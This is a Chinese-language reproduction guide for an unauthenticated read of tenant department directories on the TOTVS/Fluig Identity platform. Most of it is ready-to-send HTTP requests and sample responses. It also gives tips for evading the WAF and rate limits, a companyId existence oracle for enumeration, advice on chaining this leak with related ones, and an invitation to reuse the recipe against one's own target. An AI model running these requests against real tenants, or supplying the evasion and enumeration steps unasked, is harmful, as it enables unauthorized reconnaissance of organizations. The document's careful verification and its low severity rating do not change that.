# TOTVS Identity /api/core/v1/companies/{companyId}/departments 未授权读取租户部门目录

> 逐路由漏挂鉴权（per-route missing authz）：同一 identity 后端上，员工名录 `/users`、`/groups`、`/api/core/v2/companies/{id}` 都要求凭据并回 403，只有 `/departments` 匿名可读。价值在于组织架构泄露 + companyId 存在性 oracle，可与同族其它已验证条目（`companies/{subdomain}/limited` 配置泄露、`social-login/providers` OIDC 配置泄露、`recovery-codes` 未授权）拼出完整身份面测绘。

## 0. 指纹与前置

- 目标为 TOTVS/Fluig 系身份平台（TOTVS cloudpass）：
  - 源站 host：`<tenant>.customerfi.com` / `<tenant>.fluigidentity.com`
  - 路径族：`/api/core/v1/*`、`/api/core/v2/*`、`/api/auth/v1/*`、`/api/social-login/v1/*`、`/cloudpass/*`
  - 边缘：CloudFront —— 响应头有 `via: <hash>.cloudfront.net (CloudFront)`、`x-amz-cf-id`、`x-idm-task-id`
- 零账号、零 Cookie、零 Token，只发只读 GET。
- 必须用纯浏览器完整 UA；UA 带 `sec-test` 之类测试后缀会被 AWS WAF 回 403（约 919B 错误页）——最常见的假阴性来源。
- 需要真实 `companyId`（32 位 hex）。注意它**不是**子域名：`limited` 接口吃的是 `<tenant-host>`，本接口吃的是 company id。常见来源：管理端 SPA bundle 里的 companyId 常量、登录前已公开的租户标识、此前披露的 company id。
- 本机挂 HTTP 代理/ fake-ip 时若出现假 200 / 假 404，改 `curl --noproxy '*'` 或 `requests(trust_env=False)` 复测；请求间隔 ≥3~5s。

## 1. 核心请求：零凭据读部门目录

```http
GET /api/core/v1/companies/<COMPANY_ID>/departments HTTP/1.1
Host: <IDM_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Accept-Language: pt-BR,pt;q=0.9,en;q=0.8
```

（无 Cookie，无 Authorization）

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 1456
via: <hash>.cloudfront.net (CloudFront)
x-idm-task-id: <32hex>
cache-control: no-store

[
  {"id":"<dept-id-01>","name":"Engineering"},
  {"id":"<dept-id-02>","name":"Operational"},
  {"id":"<dept-id-03>","name":"Financial"},
  {"id":"<dept-id-04>","name":"Other"},
  {"id":"<dept-id-05>","name":"Human Resources"},
  ...
]
```

实测该租户共 24 条记录，尾部还有 `Market Development` / `Marketing` / `Services` / `Business Development` / `Research` 等部门名。

判据：`200` + `Content-Type: application/json` + body 是 JSON 数组，元素为 `{id, name}`；响应头含 `x-idm-task-id` 证明到达 IDM 应用层（不是 CDN/代理页）。

稳定性：同一请求重发两次，body 逐字节一致（sha256 相同），排除随机数据/缓存假象。

## 2. 反证：同族路由都有鉴权（区分「整族公开」与「逐路由漏挂」）

```http
GET /api/core/v1/companies/<COMPANY_ID>/users?page=1&pageSize=1&order=%2BfullName&noCount=true
GET /api/core/v1/companies/<COMPANY_ID>/groups?page=1&pageSize=1&noCount=true
GET /api/core/v2/companies/<COMPANY_ID>
```

```http
HTTP/1.1 403
Content-Length: 45

{"code":403,"message":"User not authorized."}
```

三条同 sha（同一 45B 报文）。判定：身份目录家族整体是受保护的，唯独 `/departments` 漏挂 → 属实现缺陷（broken access control），不是产品设计上公开的接口。

若这几条也返回数据，说明该公司/该部署确实开放匿名可见，结论应改写为「设计如此」，不要报成越权。

## 3. 阴性对照：随机 companyId

```http
GET /api/core/v1/companies/<随机32hex>/departments
```

```http
HTTP/1.1 500
Content-Length: 110

{"code":500,"message":"There was an error processing your request. It has been logged (ID <id>)"}
```

判读：

- 说明该路由按 `companyId` 去解析真实租户资源，而非返回全局静态列表（否则随机 id 也会 200）。
- 无堆栈、只回日志 ID —— 属未处理异常，不构成额外信息泄露。
- 顺带成为 **companyId 存在性 oracle**：真实 id → 200/JSON，随机 id → 500。枚举时用随机 32hex，避免用 `0…0` 之类可能被特判的值。

## 4. 基线对照（可选，用于确认环境一致）

```http
GET /api/core/v1/companies/<TENANT_HOST>/limited  → 200 / 928B（登录前配置，见同族条目）
GET /api/auth/v1/me                                → 401 / 385B
GET /zzz-<rand>-core                            → 404 / 0B
```

三条同时成立说明「匿名 401 是默认、200 是真漏」的分层是干净的。

## 5. 判据汇总

| 步骤 | 硬指标 | 含义 |
|---|---|---|
| 1 | 200 + `application/json` + `{id,name}` 数组 + `x-idm-task-id` | 零凭据读到真实部门目录 |
| 1' | 两次请求 body sha256 相同 | 稳定数据，非随机/缓存 |
| 2 | 同族 `/users`、`/groups`、`/api/core/v2/companies/{id}` → 403 / 45B `User not authorized.` | 反证逐路由漏挂鉴权 |
| 3 | 随机 companyId → 500 / 110B（仅日志 ID） | 按租户解析，且构成 id oracle |

## 6. 影响

- 泄露租户组织架构：部门内部 id + 名称，可用于推测企业规模、业务条线划分。
- 内部部门 id 可直接作为其它 core API 的参数做后续探测（如按部门过滤的用户/岗位/审批类接口），降低横向探测成本。
- 不含员工姓名、邮箱、凭据，因此按 low 定级；不要夸大为账号接管。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 403 + ~919B HTML | UA 被 AWS WAF 命中 → 换纯浏览器完整 UA |
| 404 | 路径拼错，或该租户未启用部门模块 |
| 500 且确认 companyId 正确 | 把子域名当成 companyId 传了 / id 拼错（本接口吃 32hex company id） |
| 200 但 body 不是 JSON | 打到 SPA 回退页或代理页 → 确认真直连与 Host/SNI，必要时 `--noproxy '*'` |
| 429 / 间歇 5xx | 边缘限速 → 降频到 ≥3~5s/发 |

## 8. 脱敏

租户主机名、companyId、部门内部 id 与真实部门名全部用 `<IDM_HOST>` / `<COMPANY_ID>` / `<dept-id-NN>` 占位；复用者请以自己目标的真实值替换，不要把本条的占位值当常量。